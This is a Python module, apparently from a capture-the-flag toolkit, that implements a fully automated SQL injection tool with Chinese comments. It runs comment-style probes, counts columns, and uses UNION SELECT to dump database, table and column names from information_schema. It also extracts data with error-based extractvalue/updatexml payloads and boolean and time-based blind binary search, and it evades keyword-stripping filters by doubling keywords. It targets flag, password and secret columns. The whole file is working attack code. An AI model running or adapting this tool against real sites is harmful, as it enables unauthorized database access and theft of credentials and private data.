"""SQL 注入（UNION 取数为主，布尔盲注兜底）。

移植自 sqlx.sh，逻辑顺序完全一致：
  注释符轮询 -> 列数 -> 回显列 -> 库名 -> 表名 -> 列名 -> 逐列 dump
额外增强：
  * 参数位置可指定（默认 auto：从表单/URL 里挑 username/password 类字段）
  * 盲注模式（--blind）：用 and/asleep 差异 + 二分法提取任意子查询
  * 失败自动 GET->POST 重试（form 写 get、后端读 POST 的站很常见）
"""
from __future__ import annotations

import re
import time

from .util import Budget, Run, hit, say, step, strip_tags, trim, warn
from .web import Session

COMMENTS = ["#", "-- -", "--+-", "-- - -", "/*"]
ERR_PAT = re.compile(
    r"unknown column|different number|error in your sql|operand should|syntax|"
    r"sql syntax|near\b|mariadb|mysql|sqlite|unclosed|unrecognized", re.I)
OK_PAT = re.compile(r"success|welcome|hello|登录成功|admin|uid=|flag|ctf", re.I)
BAD_PAT = re.compile(r"wrong|error|失败|invalid|denied|not allowed|hack|forbidden", re.I)

STOP = set("""select union from where group concat information schema tables columns table column
database wrong error hello success login username password allowed only char enough money
commodity found target your you the and for not with is are was check manual mariadb mysql
sqlite server version right near line syntax have use this that page welcome logout submit
flag html body head title form action method input type name value div span script php""".split())

GUESS_TABLES = ("flag flags flag1 love l0ve1ysq1 user users admin member members account "
                "note notes secret secrets data").split()
GUESS_COLS = "flag password pass passwd pwd secret username user name id value data content".split()


KW_RE = re.compile(
    r"\b(union|select|or|and|from|where|order|by|group|concat|database|"
    r"information_schema|limit|offset|sleep|if)\b", re.I)

# 按"被删掉的片段"双写：过滤器 remove("or") 时 or -> oorr、information_schema -> infoorrmation_schema
_TOKENS = ("union", "select", "from", "where", "and")


def _wrap(token: str, text: str) -> str:
    return re.sub(
        re.escape(token),
        lambda m, t=token: t[: len(t) // 2] + m.group(0) + t[len(t) // 2 :],
        text, flags=re.I)


def dbl(payload: str) -> str:
    """绕过"直接删除关键字"的过滤器：每个关键字包一层自己，删一次后正好还原。"""
    out = payload
    for t in _TOKENS:
        out = _wrap(t, out)
    out = re.sub("or", lambda m: "o" + m.group(0) + "r", out, flags=re.I)
    return out


class SQLi:
    def __init__(self, url: str, p1: str = "", p2: str = "", method: str = "get",
                 budget: float = 300, out: Run | None = None, sess: Session | None = None):
        self.url = url
        self.p1 = p1
        self.p2 = p2
        self.method = method.lower()
        self.bud = Budget(budget)
        self.run = out or Run("sqlx")
        self.s = sess or Session(timeout=8)
        self.base = ""
        self.base_words: set[str] = set()
        self.cols = 0
        self.echocol = 0
        self.comment = ""
        self.injected = False
        self.db = ""
        self.dw = False
        self.pre = "'"          # 数字型注入时置空

    # ---------- 底层 ----------
    def q(self, payload: str, second: str = "1", settle: float = 0.0) -> str:
        if settle:
            time.sleep(settle)
        if self.dw:
            payload = dbl(payload)
        data = {self.p1: payload, self.p2: second} if self.p2 else {self.p1: payload}
        data = {**(getattr(self, "extra", None) or {}), **data}
        r = self.s.post(self.url, data=data) if self.method == "post" else self.s.get(self.url, params=data)
        self.run.harvest(r.text)
        return r.text

    def qs(self, payload: str) -> str:
        return strip_tags(self.q(payload))

    def ex(self, expr: str) -> str:
        """构造 union 查询：子查询加括号，函数/字段裸用。"""
        e = expr
        if re.match(r"(?i)^select\s", e):
            e = f"({e})"
        parts = [e if i + 1 == self.echocol else str(i + 1) for i in range(self.cols)]
        return self.pre + " union select " + ",".join(parts) + self.comment

    # ---------- 1 判定 ----------
    def detect(self) -> bool:
        self.base = self.q("1", "1")
        if len(self.base) < 10:
            warn(f"目标无响应或整站跳转（{len(self.base)}B）：检查 URL / 参数名 / 是否应 POST")
            return False
        self.base_words = set(re.findall(r"[A-Za-z0-9_]{3,}", strip_tags(self.base)))
        self.auto_dw()          # 先探过滤器：有的题把 or/union/select 直接删掉
        for c in COMMENTS:
            for pl in (f"admin' or 1=1{c}", f"admin' or '1'='1{c}", f"admin' or 1=1 {c}",
                       f"admin'{c}", f"admin'){c}", f"1'{c}"):
                r = self.q(pl)
                if not r or r == self.base:
                    continue
                t = strip_tags(r)
                if ERR_PAT.search(t) or BAD_PAT.search(t):
                    continue
                if OK_PAT.search(t) or len(t) != len(strip_tags(self.base)):
                    hit(f"注入命中: {self.p1}={pl}")
                    self.comment, self.injected = c, True
                    return True
        # 数字型（id=1 直接拼）：不带引号，尝试 or 1=1 / 布尔差异
        for c in COMMENTS:
            t1 = self.q(f"1 or 1=1{c}")
            if t1 and t1 != self.base and not ERR_PAT.search(strip_tags(t1)):
                hit(f"数字型注入命中: {self.p1}=1 or 1=1{c}")
                self.pre, self.comment, self.injected = "", c, True
                return True
        a1, a2 = self.q("1 and 1=1#"), self.q("1 and 1=2#")
        if a1 and a2 and a1 != a2:
            hit("数字型布尔差异可见，按盲注处理")
            self.pre, self.comment, self.injected = "", "#", True
            return True
        a, b = len(self.q("admin' and 1=1-- -")), len(self.q("admin' and 1=2-- -"))
        if a and b and a != b:
            hit(f"布尔差异可见（{a} vs {b}），按盲注处理")
            self.comment, self.injected = "-- -", True
            return True
        return False

    def detect_with_fallback(self) -> bool:
        if self.detect():
            return True
        if self.method != "post":
            say("  GET 无差异，自动改 POST 重试一次（常见的 form 方法写错）")
            self.method = "post"
            if self.detect():
                return True
        warn("GET/POST 都无差异 —— 可能不是注入点，或参数名不对")
        warn(f"可试: python ctf.py sqlx {self.url} -p <用户参数>,<口令参数>")
        return False

    def auto_dw(self) -> None:
        """目标把 or/union/select 当字符串删掉时（SQL 错误里关键字消失），改双写。"""
        c = self.comment or "#"
        t = strip_tags(self.q("1' or 1=1" + c))
        if not re.search(r"near|syntax|error in your sql", t, re.I):
            return                      # 连 or 都没被过滤，不用改
        t2 = strip_tags(self.q("1' oorr 1=1" + c))
        if re.search(r"near|syntax|error in your sql", t2, re.I):
            return                      # 双写也没救，交给后面的探测
        self.dw = True
        hit("检测到关键字删除型过滤（or/union/select），已切双写绕过")

    def pick_comment(self) -> str:
        """判定通过的注释符不一定真能注释掉尾部语句（有的库/过滤只认 -- ）。
        用 union 探针验证：谁不报语法错就用谁。"""
        order = [self.comment] + [c for c in COMMENTS if c != self.comment]
        for c in order:
            t = self.qs(self.pre + " union select 1,2,3" + c)
            if re.search(r"error in your sql|syntax|unrecognized|near\b", t, re.I):
                continue
            if t.strip():
                if c != self.comment:
                    say(f"  注释符回退：{self.comment} -> {c}")
                self.comment = c
                return c
        return self.comment

    # ---------- 2 列数 / 3 回显列 ----------
    def find_cols(self) -> int:
        for n in range(1, 16):
            if self.bud.over(2):
                break
            t = self.qs(f"{self.pre} order by {n}{self.comment}")
            if re.search(r"unknown column|different number|error in your sql|operand should", t, re.I):
                self.cols = n - 1
                break
        if self.cols <= 0:
            for n in range(1, 16):
                t = self.qs(self.pre + " union select " + ",".join("1" for _ in range(n)) + self.comment)
                if re.search(r"different number|error in your sql", t, re.I):
                    self.cols = n - 1
                    break
        if self.cols <= 0:
            self.cols = 3
        say(f"  列数 = {self.cols}")
        return self.cols

    def find_echo(self) -> int:
        mark = f"ctfmk{int(time.time()) % 10 ** 6}"
        for i in range(1, self.cols + 1):
            parts = [f"'{mark}'" if j == i else str(j) for j in range(1, self.cols + 1)]
            if mark in self.qs(self.pre + " union select " + ",".join(parts) + self.comment):
                self.echocol = i
                say(f"  回显列 = {i}")
                return i
        self.echocol = 2 if self.cols >= 2 else 1
        warn(f"回显列未探到（可能盲注），按第 {self.echocol} 列尝试")
        return self.echocol

    # ---------- 4 元数据 ----------
    def newwords(self, text: str) -> list[str]:
        out = []
        for w in sorted(set(re.findall(r"[A-Za-z0-9_]{3,40}", text or ""))):
            if w in self.base_words or w.lower() in STOP:
                continue
            out.append(w)
        return out

    def get_db(self) -> str:
        for f in ("database()", "schema()", "@@database"):
            o = self.echo_diff(self.q(self.ex(f)))
            if not o or re.search(r"error|unknown|syntax", o, re.I):
                continue
            ui = {x.lower() for x in self._ui_tokens()} | {"your", "uid", "email", "is",
                                                          "hello", "wrong", "error", "success", "login"}
            toks = [w for w in re.findall(r"[A-Za-z0-9_$-]{2,32}", o) if w.lower() not in ui]
            if toks:
                v = max(toks, key=len)
                self.db = v
                return v
        return ""

    def get_tables(self) -> list[str]:
        queries = [
            "select group_concat(table_name) from information_schema.tables where table_schema=database()",
            "select group_concat(table_name) from information_schema.tables where table_schema=schema()",
            "select group_concat(table_name) from information_schema.tables where table_schema not in "
            "('information_schema','mysql','performance_schema','sys')",
        ]
        for q in queries:
            o = self.echo_diff(self.q(self.ex(q)))     # 只取回显行，避免把整页单词当表名
            ui = self._ui_tokens()
            ws = [w for w in re.findall(r"[A-Za-z_][A-Za-z0-9_]{1,30}", o) if w not in ui]
            if ws:
                say("  tables: " + trim(" ".join(ws), 200))
                self.run.save("tables.txt", "\n".join(ws))
                return ws
        warn("元数据拿不到（盲注/被过滤），改用常见表名")
        return list(GUESS_TABLES)

    def echo_diff(self, page: str) -> str:
        """取响应里"基线页没有"的文本行——回显注入的通用取值方式。"""
        base = {l.strip() for l in strip_tags(self.base).splitlines() if l.strip()}
        out = [l.strip() for l in strip_tags(page).splitlines()
               if l.strip() and l.strip() not in base]
        return "\n".join(out)

    def _ui_tokens(self) -> set:
        """用一条无害 union 取"回显外壳"里的固定词（your / uid / email / is …），后面过滤掉。"""
        if getattr(self, "_ui", None) is None:
            mark = "qzqzqzqz"
            parts = [f"'{mark}'" if i + 1 == self.echocol else "1" for i in range(self.cols)]
            d = self.echo_diff(self.q(self.pre + " union select " + ",".join(parts) + self.comment))
            self._ui = set(re.findall(r"[A-Za-z_]{2,20}", d)) - {mark}
        return self._ui

    def get_columns(self, table: str) -> list[str]:
        o = self.echo_diff(self.q(self.ex(f"select group_concat(column_name) "
                                          f"from information_schema.columns "
                                          f"where table_name='{table}'")))
        ui = self._ui_tokens() - {"password", "pass", "user", "username", "name", "email"}
        cand = [w for w in re.findall(r"[A-Za-z_][A-Za-z0-9_]{1,30}", o)
                if re.match(r"^[A-Za-z_][A-Za-z0-9_]*$", w) and w not in ui]
        # 候选逐个验证：真列能查出值，假列（回显模板里的词）直接报 unknown column
        good = []
        for c in cand:
            probe = self.qs(self.ex(f"select `{c}` from `{table}` limit 1"))
            if not re.search(r"unknown column|error in your sql|syntax", probe, re.I):
                good.append(c)
        return good or list(GUESS_COLS)

    # ---------- 5 dump ----------
    def dump(self) -> bool:
        tables = self.get_tables()
        prio = [t for t in tables
                if re.search(r"flag|love|l0ve|secret|admin|pass|message|comment|board|note|log|info|user", t, re.I)]
        other = [t for t in tables if t not in prio][:8]
        say(f"  优先表: {' '.join(prio) or '无'}   其它: {' '.join(other) or '无'}")
        for t in prio + other:
            if self.bud.over(3) or self.run.flags:
                break
            cols = self.get_columns(t)
            cols.sort(key=lambda c: 0 if re.search(r"flag|pass|pwd|secret|value|data|content|user|name", c, re.I) else 1)
            for c in cols:
                if self.bud.over(2):
                    return bool(self.run.flags)
                # 新写入的数据在末尾：group_concat 会截断，改成"最新一行"单独取。
                # 注意必须按主键 id 倒序——按列值倒序（order by 1）排的是字符串，"Pikachu…" 比 "CTF2{…}" 大
                o = ""
                for kc in ("id", "ID", "Id", "uid"):
                    o = self.echo_diff(self.q(self.ex(
                        f"(select `{c}` from `{t}` order by `{kc}` desc limit 1)")))
                    if o and not re.search(r"error|unknown column|syntax", o, re.I):
                        break
                    o = ""
                if not o:
                    o = self.echo_diff(self.q(self.ex(
                        f"(select `{c}` from `{t}` order by 1 desc limit 1)")))
                o2 = self.echo_diff(self.q(self.ex(
                    f"select group_concat(`{c}` order by 1 desc) from `{t}`")))
                for chunk in (o, o2):
                    if self.run.harvest(chunk):
                        hit(f"FLAG in {t}.{c}")
                        return True
                # 第三条路：按内容模糊搜（新数据被后来的写入挤掉，或 group_concat 被 max_len 截断）
                for kw in ("%CTF%", "%flag%", "%FLAG%"):
                    o3 = self.echo_diff(self.q(self.ex(
                        f"select `{c}` from `{t}` where `{c}` like '{kw}' limit 1")))
                    if self.run.harvest(o3):
                        hit(f"FLAG in {t}.{c} (like {kw})")
                        return True
                    if o3:
                        o = o3
                        break
                text = (o + "\n" + o2).strip()
                if len(text) > 3 and text not in strip_tags(self.base):
                    self.run.save(f"dump_{t}_{c}.txt", text)
        return bool(self.run.flags)

    # ---------- 盲注（可选） ----------
    def blind_extract(self, expr: str, maxlen: int = 80) -> str:
        """对任意返回字符串的表达式做二分提取：先定长度再逐字符。"""
        out = []
        lo, hi = 1, maxlen
        while lo < hi:
            mid = (lo + hi) // 2
            t = self.qs(f"' and length(({expr}))>{mid}{self.comment}")
            if OK_PAT.search(t):
                lo = mid + 1
            else:
                hi = mid
        n = lo
        for i in range(1, n + 1):
            lo, hi = 32, 126
            while lo < hi:
                mid = (lo + hi) // 2
                t = self.qs(f"' and ascii(substr(({expr}),{i},1))>{mid}{self.comment}")
                if OK_PAT.search(t):
                    lo = mid + 1
                else:
                    hi = mid
            out.append(chr(lo))
        return "".join(out)

    # ---------- 报错注入 / 时间盲 ----------
    def error_based(self) -> str:
        """extractvalue / updatexml 一次回显 32 字符，比盲注快得多。"""
        exprs = ["database()", "version()",
                 "concat(0x7e,(select group_concat(table_name) from information_schema.tables "
                 "where table_schema=database()),0x7e)",
                 "concat(0x7e,(select group_concat(column_name) from information_schema.columns "
                 "where table_schema=database()),0x7e)"]
        for ex in exprs:
            for fn in ("extractvalue(1,concat(0x7e,{}))", "updatexml(1,concat(0x7e,{}),1)"):
                for cm in (self.comment or "-- -", "#"):
                    t = self.qs(f"' and {fn.format(ex)}{cm}")
                    m = re.search(r"XPATH syntax error:\s*'([^']*)'", t or "")
                    if m and m.group(1).strip("~"):
                        hit(f"报错注入回显: {m.group(1)[:100]}")
                        if self.run:
                            self.run.save("error_based.txt", m.group(1))
                        return m.group(1)
        return ""

    def _timed(self, cond: str, wait: float = 1.2) -> bool:
        payload = f"' and ({cond}) and sleep({wait}){self.comment or '-- -'}"
        t0 = time.time()
        self.qs(payload)
        return (time.time() - t0) >= wait * 0.8

    def blind_time(self, maxlen: int = 48) -> str:
        """确认时间盲后二分提取字符串。每字符 ~7 次请求，慢但通用。"""
        if not self._timed("1=1"):
            return ""
        hit("时间盲注入确认（sleep 生效）")
        out = []
        for i in range(1, maxlen + 1):
            lo, hi = 31, 127
            while lo < hi:
                mid = (lo + hi) // 2
                if self._timed(f"ascii(substr(({{E}}),{i},1))>{mid}"):
                    lo = mid + 1
                else:
                    hi = mid
            if lo <= 31:
                break
            out.append(chr(lo))
            if "}" in chr(lo):
                break
        return "".join(out)

    def time_blind(self) -> list[str]:
        """盲注兜底：库名 -> 表名 -> 逐列 group_concat，命中整串再交给 flag 抽取。"""
        step("时间盲注兜底")
        if not self._timed("1=1"):
            say("  未见时间盲（sleep 未生效，或 WAF 拦了）")
            return []
        hit("时间盲注入确认")
        db = self._blind_str("database()") or self._blind_str("schema()")
        if db:
            say(f"  database = {db}")
        q = "select group_concat(table_name) from information_schema.tables"
        if db:
            q += f" where table_schema='{db}'"
        tables = [t.strip() for t in re.split(r"[,;|]", self._blind_str(q)) if t.strip()]
        say(f"  tables = {','.join(tables[:6]) or '（取不到）'}")
        order = [t for t in tables if re.search(r"flag|l0ve|secret|user|pass", t, re.I)] + tables
        for t in dict.fromkeys(order):
            for c in ("flag", "password", "passwd", "secret", "value", "name", "id"):
                v = self._blind_str(f"select group_concat(`{c}`) from `{t}`")
                if v:
                    say(f"  {t}.{c} = {trim(v, 120)}")
                    if self.run:
                        self.run.save(f"blind_{t}_{c}.txt", v)
                        if self.run.harvest(v):
                            return list(self.run.flags)
        return []

    def _blind_str(self, expr: str, maxlen: int = 48) -> str:
        """按字符二分提取（时间盲），不需要回显。"""
        tpl = expr
        out = []
        for i in range(1, maxlen + 1):
            lo, hi = 31, 127
            while lo < hi:
                mid = (lo + hi) // 2
                cond = f"ascii(substr(({tpl}),{i},1))>{mid}"
                if self._timed(cond):
                    lo = mid + 1
                else:
                    hi = mid
            if lo <= 31:
                break
            out.append(chr(lo))
        return "".join(out)

    # ---------- 主流程 ----------
    def run_all(self) -> list[str]:
        step(f"SQL 注入 {self.url}  参数 {self.p1}/{self.p2}  方法 {self.method}")
        if not self.detect_with_fallback():
            self.run.report()
            return []
        self.auto_dw()
        self.pick_comment()
        say(f"  注释符 = {self.comment}")
        self.find_cols()
        self.find_echo()
        db = self.get_db()
        say(f"  database = {db or '（无回显，走常见表名）'}")
        if not self.dump():
            self.error_based()
            if not self.run.flags:
                self.time_blind()
        self.run.report()
        return list(self.run.flags)
